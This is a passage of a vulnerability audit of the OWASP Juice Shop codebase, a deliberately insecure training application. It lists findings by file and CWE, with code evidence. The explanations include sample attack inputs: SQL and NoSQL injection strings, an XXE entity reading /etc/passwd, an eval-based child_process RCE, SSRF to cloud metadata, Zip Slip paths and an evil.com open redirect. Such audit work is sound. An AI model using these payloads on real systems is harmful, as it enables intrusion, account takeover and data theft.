challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
```
- **Explanation**: User-supplied XML is parsed with entity expansion enabled (`parseXmlString` resolves external entities, as evidenced by the `/etc/passwd` / `system.ini` matching checks). An attacker uploads a `.xml` file containing an external entity DTD (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary local files, or a billion-laughs payload to exhaust memory/CPU (the code itself acknowledges a resulting DoS via `xxeDosChallenge`).

### [HIGH] Zip Slip — path traversal in ZIP extraction
- **File**: `routes/fileUpload.ts:31-34`
- **CWE**: CWE-22
- **Evidence**:
```
const absolutePath = path.resolve('uploads/complaints/' + fileName)
...
if (absolutePath.includes(path.resolve('.'))) {
  await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
}
```
- **Explanation**: The entry filename is not sanitized; the containment check uses a substring `includes()` on the resolved path instead of verifying the path is actually inside `uploads/complaints/`. A ZIP entry named `../ftp/legal.md` resolves to `<root>/ftp/legal.md`, which still `includes(path.resolve('.'))` and is written outside the intended directory. An attacker can overwrite arbitrary files within the application root (e.g., `../package.json`, config files, or executable assets), leading to code execution or data destruction.

### [MEDIUM] Reflected file content / error message injection in error responses
- **File**: `routes/fileUpload.ts:83,94,116,127`
- **CWE**: CWE-79
- **Evidence**:
```
next(new Error('B2B customer complaints via file upload have been deprecated for security reasons: ' + utils.trunc(xmlString, 400) + ' (' + file.originalname + ')'))
```
- **Explanation**: Unsanitized attacker-controlled data (parsed XML content, YAML parse output, and the raw `originalname` filename) is embedded directly into error messages that are rendered by the frontend error handler. If the error handler renders the message as HTML (as in the Juice Shop UI), an attacker can inject markup/scripts via the filename or file content, resulting in stored/reflected XSS against anyone viewing the error.

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA verification bypass when no captcha exists
- **File**: `routes/imageCaptcha.ts:52`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```ts
if (!captchas[0] || req.body.answer === captchas[0].answer) {
  next()
}
```
- **Explanation**: The condition uses `||` instead of `&&`. If no recent captcha record exists for the user (e.g., the user never requested one, or simply doesn't call the captcha endpoint first), `captchas[0]` is `undefined` and the check short-circuits to `true`, calling `next()` and passing verification. An attacker can bypass any CAPTCHA-protected flow (e.g., feedback submission) by simply never requesting a captcha, defeating the anti-automation control entirely.

### [MEDIUM] CAPTCHA answer disclosed in API response
- **File**: `routes/imageCaptcha.ts:31`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```ts
const imageCaptcha = {
  image: captcha.data,
  answer: captcha.text,
  UserId: user.data.id
}
const imageCaptchaInstance = ImageCaptchaModel.build(imageCaptcha)
await imageCaptchaInstance.save()
res.json(imageCaptcha)
```
- **Explanation**: The plaintext captcha solution (`answer`) is returned in the JSON response alongside the image. Any client (or automated script) can read the answer directly without solving the image, rendering the CAPTCHA ineffective against bots and enabling trivially automated abuse of captcha-protected endpoints.

## routes/login.ts

### [CRITICAL] SQL Injection in login query
- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```
models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`, { model: UserModel, plain: true })
```
- **Explanation**: The `email` field from the request body is concatenated directly into the raw SQL query without parameterization or escaping. An attacker can submit `email = "' OR deletedAt IS NOT NULL --"` (or `' OR '1'='1' --`) to bypass authentication entirely and log in as any user, including the admin, without knowing the password. Since the password portion is hashed before interpolation, injection via `email` alone suffices to control the query's WHERE clause, leading to full authentication bypass and account takeover.

## routes/metrics.ts

### [MEDIUM] Unauthenticated exposure of sensitive application metrics
- **File**: `routes/metrics.ts:84-94`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    challengeUtils.solveIf(challenges.exposedMetricsChallenge, () => {
      const userAgent = req.headers['user-agent'] ?? ''
      const ignoredUserAgents = config.get<string[]>('challenges.metricsIgnoredUserAgents')
      return !ignoredUserAgents.some((ignoredUserAgent) => userAgent.includes(ignoredUserAgent))
    })
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The metrics endpoint serves the full Prometheus registry to any caller with no authentication or authorization check. The exposed metrics include internal operational data such as total wallet balances across all users (`wallet_balance_total`), registered user counts by role, order/review/complaint counts, cheat scores, and the exact application version (`version_info`). An unauthenticated attacker can enumerate this data to profile the application, gauge business activity, and identify the deployed version for targeted exploitation of known vulnerabilities.

## routes/profileImageUrlUpload.ts

### [HIGH] Server-Side Request Forgery (SSRF) via user-controlled `imageUrl`
- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918
- **Evidence**:
```
const url = req.body.imageUrl
...
const response = await fetch(url)
```
- **Explanation**: The server fetches an arbitrary URL supplied in the request body with no allow-list, scheme restriction, or network egress filtering. An authenticated attacker can point `imageUrl` at internal services (e.g. `http://localhost:3000/#/score-board`, cloud metadata endpoints like `http://169.254.169.254/latest/meta-data/`, internal admin APIs) and have the server make requests on their behalf, bypassing network segmentation. The response body is even written to disk and the URL is stored, enabling partial exfiltration of internal responses. This is the classic SSRF that the code itself acknowledges via the `abused_ssrf_bug` flag on line 20.

### [MEDIUM] Arbitrary URL stored as profile image enabling stored XSS / content injection
- **File**: `routes/profileImageUrlUpload.ts:36`
- **CWE**: CWE-79
- **Evidence**:
```
await user?.update({ profileImage: url })
```
- **Explanation**: On fetch failure, the raw attacker-controlled string is persisted as the user's `profileImage` with no validation or sanitization. If the profile page renders this value in an `img src` or similar attribute without encoding, an attacker can store a `javascript:` URI or an `onerror`-bearing value (depending on the frontend template), leading to stored XSS against other users viewing the profile, or at minimum injection of arbitrary external content into the application.

## routes/redirect.ts

### [HIGH] Open Redirect via Allowlist Bypass
- **File**: `routes/redirect.ts:14-18`
- **CWE**: CWE-601
- **Evidence**:
```
const toUrl: string = query.to as string
if (security.isRedirectAllowed(toUrl)) {
  ...
  res.redirect(toUrl)
```
- **Explanation**: The handler redirects the user to an attacker-controlled `?to=` query parameter. The only protection is `security.isRedirectAllowed()`, whose companion allowlist logic in this file (`isUnintendedRedirect`, line 29) uses `toUrl.startsWith(allowedUrl)` — a prefix/substring match rather than exact-origin matching. This pattern is trivially bypassed by URLs that merely begin with (or contain) an allowlisted host, e.g. `https://github.com.bkimminich.evil.com/` or `https://github.com/?next=https://evil.com`, causing the server to issue a redirect to an attacker-controlled domain. An attacker can craft a link like `https://<juice-shop>/redirect?to=https://evil.com...` to phish users, since the victim initially sees a trusted domain in the URL bar. Impact: phishing/credential theft via trusted-domain redirect.

## routes/resetPassword.ts

### [MEDIUM] No rate limiting on security answer verification enables brute-force account takeover
- **File**: `routes/resetPassword.ts:41`
- **CWE**: CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Evidence**:
```
if ((data != null) && security.hmac(answer) === data.answer) {
```
- **Explanation**: The endpoint resets a user's password based solely on knowledge of the email and the security answer. There is no rate limiting, lockout, captcha, or token-based flow — an attacker can enumerate a known user's email and submit unlimited guesses for the security answer (which are often low-entropy, publicly researchable facts like pet or maiden name). Once a guess matches, the attacker sets a new password and takes over the account. Additionally, the comparison `security.hmac(answer) === data.answer` is a non-constant-time string comparison, permitting (in principle) a timing side channel to recover the HMAC byte-by-byte, though the missing rate limiting is the primary exploitable flaw.

## routes/search.ts

### [CRITICAL] SQL Injection in product search
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```
models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`)
```
- **Explanation**: The user-controlled query parameter `req.query.q` is interpolated directly into a raw SQL string with no parameterization or escaping. An attacker can supply a crafted `q` value (e.g. `q=%')) UNION SELECT id, email, password, ... FROM Users--`) to break out of the LIKE clause and execute arbitrary SQL — UNION-based extraction of the entire Users table (emails and password hashes), reading other tables, or modifying/deleting data. The challenge-checking code itself confirms that exfiltrating user credentials via this injection is possible.

## routes/showProductReviews.ts

### [HIGH] NoSQL Injection via `$where` string concatenation
- **File**: `routes/showProductReviews.ts:36`
- **CWE**: CWE-943
- **Evidence**:
```
db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((reviews: Review[]) => {
```
- **Explanation**: `req.params.id` is concatenated directly into a JavaScript `$where` clause. Even when the challenge is disabled, the "mitigation" only truncates the input to 40 characters (line 31) — it is never sanitized or type-cast in that case. An attacker can supply a payload such as `1; sleep(2000)` or `' || true || '` to inject arbitrary JavaScript executed server-side by MongoDB, enabling data exfiltration (e.g., `this.product == 1 || true` returns all reviews), blind boolean/timing-based extraction of arbitrary collection data, and denial of service via the blocking `sleep` (line 17–26). The `$where` operator executes raw JS, so the truncation to 40 chars does not prevent injection — short payloads like `1||true||'` remain fully exploitable.

## routes/trackOrder.ts

### [CRITICAL] NoSQL (MongoDB) injection via `$where` string concatenation
- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```ts
db.ordersCollection.find({ $where: `this.orderId === '${id}'` }).then((order: any) => {
```
- **Explanation**: The user-controlled `req.params.id` is interpolated directly into a JavaScript `$where` expression. An attacker can break out of the string literal, e.g. with `' || true || ''` (or `' || db.ordersCollection.find()...`), causing the server-side JS to evaluate arbitrary conditions and return all orders (or other data), bypassing authorization. Since `$where` executes arbitrary JavaScript, in some MongoDB configurations this can escalate to full server-side code execution. The truncation/sanitization on line 15 only applies when the XSS challenge is disabled, and even then single quotes and other characters are not reliably stripped, so injection remains possible.

## routes/updateProductReviews.ts

### [HIGH] Broken Access Control – Any user can update any review (NoSQL injection in `_id`)
- **File**: `routes/updateProductReviews.ts:16-20`
- **CWE**: CWE-943
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
db.reviewsCollection.update(
  { _id: req.body.id },
  { $set: { message: req.body.message } },
  { multi: true }
)
```
- **Explanation**: The review identifier is taken directly from the request body without validating ownership or type. An attacker can supply a crafted `_id` (e.g. a NoSQL operator object like `{"$ne": null}` or another review's ID) to modify reviews belonging to other users. With `multi: true`, a query like `_id: {"$ne": null}` updates **every** review in the collection, allowing mass tampering of product reviews (forged reviews attributed to other authors). There is no authorization check that the authenticated user owns the review being modified.

## routes/updateUserProfile.ts

### [MEDIUM] Cross-Site Request Forgery (CSRF) on profile update
- **File**: `routes/updateUserProfile.ts:15-44`
- **CWE**: CWE-352
- **Evidence**:
```
return async (req: Request, res: Response, next: NextFunction) => {
  const loggedInUser = security.authenticatedUsers.get(req.cookies.token)
  ...
  const savedUser = await user.update({ username: req.body.username })
```
- **Explanation**: The endpoint performs a state-changing action (updating the user's username) based solely on the session cookie, with no CSRF token or `Origin`/`Referer` validation enforced for legitimate requests (the origin check at lines 31-36 only exists to solve a challenge, not to reject requests). An attacker can host a page that auto-submits a form to this endpoint; the browser attaches the victim's `token` cookie and the username is overwritten. Impact is amplified because the username is rendered on the profile page, enabling stored XSS via the CSRF (the classic Juice Shop CSRF chain). Additionally, `res.cookie('token', updatedToken)` at line 42 sets the session cookie without `httpOnly`, `secure`, or `sameSite` flags, making it readable by JavaScript (facilitating session theft via XSS) and more permissive for cross-site sends.

## routes/userProfile.ts

### [CRITICAL] Arbitrary Code Execution via `eval` on user-controlled username
- **File**: `routes/userProfile.ts:65`
- **CWE**: CWE-95 (Eval Injection) / CWE-1336 (SSTI)
- **Evidence**:
```ts
const code = username?.substring(2, username.length - 1)
try {
  if (!code) {
    throw new Error('Username is null')
  }
  username = eval(code) // eslint-disable-line no-eval
```
- **Explanation**: Any authenticated user can set their username to a value matching `#{...}` (e.g. `#{process.exit(1)}` or `#{require('child_process').execSync('...')}`). The route strips the `#{` and `}` and passes the contents directly to `eval()`, giving the attacker arbitrary JavaScript execution on the server — full RCE, data exfiltration, etc. The regex check `username?.match(/#{(.*)}/) !== null` is also broken (always truthy for any string since a non-match returns `null`, and `null !== null` is true), so even usernames without `#{}` reach the `eval` path with `substring` applied.

### [HIGH] Reflected XSS via unescaped username injected into Pug template
- **File**: `routes/userProfile.ts:73`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```ts
if (username) {
  template = template.replace(/_username_/g, username)
}
```
- **Explanation**: The username is inserted into the Pug template source as raw text before compilation, with no HTML/Pug escaping. A username containing `<script>alert(`xss`)</script>` (or Pug syntax such as `#{...}` interpolation) is rendered in the victim's browser, enabling stored/reflected XSS against anyone viewing the profile. The CSP set at line 91 is attacker-influenced (see below), so it cannot mitigate this.

### [MEDIUM] CSP injection via unvalidated `profileImage`
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-79 / CWE-184 (Incomplete Input Validation)
- **Evidence**:
```ts
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: `user.profileImage` is user-controlled and concatenated directly into the `Content-Security-Policy` header. Since it is inserted before the `;`, an attacker can set their profile image to a value like `x; script-src 'unsafe-inline'` (or add `script-src *`) to weaken or fully override the CSP, allowing inline scripts and defeating the header's XSS protections.

## server.ts

### [HIGH] Broken access control: unauthenticated product modification via PUT /api/Products/:id
- **File**: `server.ts:400`
- **CWE**: CWE-285
- **Evidence**:
```
/* Products: Only GET is allowed in order to view products */ // vuln-code-snippet neutral-line changeProductChallenge
app.post('/api/Products', security.isAuthorized()) // vuln-code-snippet neutral-line changeProductChallenge
// app.put('/api/Products/:id', security.isAuthorized()) // vuln-code-snippet vuln-line changeProductChallenge
app.delete('/api/Products/:id', security.denyAll())
```
- **Explanation**: The authorization middleware for `PUT /api/Products/:id` is commented out, so the finale-generated REST endpoint for updating products is reachable without authentication. Any anonymous attacker can modify product data (names, prices, descriptions) via `PUT /api/Products/<id>`, tampering with the storefront and potentially poisoning stored content rendered to other users.

### [HIGH] Rate limiter bypass via spoofable X-Forwarded-For header
- **File**: `server.ts:372-377`
- **CWE**: CWE-770 (combined with CWE-348 / CWE-307)
- **Evidence**:
```
app.enable('trust proxy')
app.use('/rest/user/reset-password', rateLimit({
  windowMs: 5 * 60 * 1000,
  max: 100,
  keyGenerator ({ headers, ip }: { headers: any, ip: any }) { return headers['X-Forwarded-For'] ?? ip } // vuln-code-snippet vuln-line resetPasswordMortyChallenge
}))
```
- **Explanation**: The rate limit key is taken directly from the client-controlled `X-Forwarded-For` header. An attacker brute-forcing `/rest/user/reset-password` (password reset for arbitrary accounts) can send a unique fake `X-Forwarded-For` value with each request to get a fresh rate-limit bucket, defeating the 100-requests-per-5-minutes limit entirely and enabling unlimited password-reset/guessing attempts.

### [MEDIUM] Permissive CORS: all origins allowed on all endpoints
- **File**: `server.ts:182-184`
- **CWE**: CWE-942
- **Evidence**:
```
/* Bludgeon solution for possible CORS problems: Allow everything! */
app.options('*', cors())
app.use(cors())
```
- **Explanation**: `cors()` with default options reflects any `Origin` and allows credentials-adjacent cross-origin access patterns. Any malicious website can read responses from authenticated API endpoints (JWT-bearing requests made by the victim's browser via JS, or cookie-authenticated flows) from a victim's browser, enabling cross-origin data theft of user data, baskets, and API responses.

### [MEDIUM] Hardcoded weak cookie-signing secret
- **File**: `server.ts:319`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```
app.use(cookieParser('kekse'))
```
- **Explanation**: The cookie parser secret is hardcoded as the trivially guessable string `'kekse'` and committed to source. Any attacker who knows this secret can forge signed cookies (e.g. `language` or any signed cookie the app relies on), and the same secret ships to every deployment, making cookie-signing integrity guarantees void.

### [MEDIUM] Sensitive directories exposed: FTP file listing and access logs served unauthenticated
- **File**: `server.ts:292-306`
- **CWE**: CWE-548 / CWE-538
- **Evidence**:
```
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true })) // vuln-code-snippet vuln-line directoryListingChallenge
app.use('/ftp(?!/quarantine)/:file', servePublicFiles()) // vuln-code-snippet vuln-line directoryListingChallenge
...
app.use('/support/logs', serveIndexMiddleware, serveIndex('logs', { icons: true, view: 'details' })) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
app.use('/support/logs/:file', serveLogFiles()) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
```
- **Explanation**: The `/ftp` directory is browsable and downloadable by any unauthenticated user, exposing internal files (including purchase order PDFs and other sensitive artifacts placed in the FTP folder). `/support/logs` exposes directory browsing and downloadable access logs, disclosing internal request data, IPs, and URLs (information disclosure aiding further attacks).

### [LOW] Verbose error handler enabled unconditionally, leaking stack traces
- **File**: `server.ts:720`
- **CWE**: CWE-209
- **Evidence**:
```
/* Error Handling */
app.use(verify.errorHandlingChallenge())
app.use(errorhandler())
```
- **Explanation**: The `errorhandler` middleware is registered without environment gating (it only suppresses stack traces when `NODE_ENV === 'production'`). In any non-production or misconfigured deployment, unhandled exceptions return full stack traces, file paths, and internal details to attackers, facilitating exploitation of other flaws.
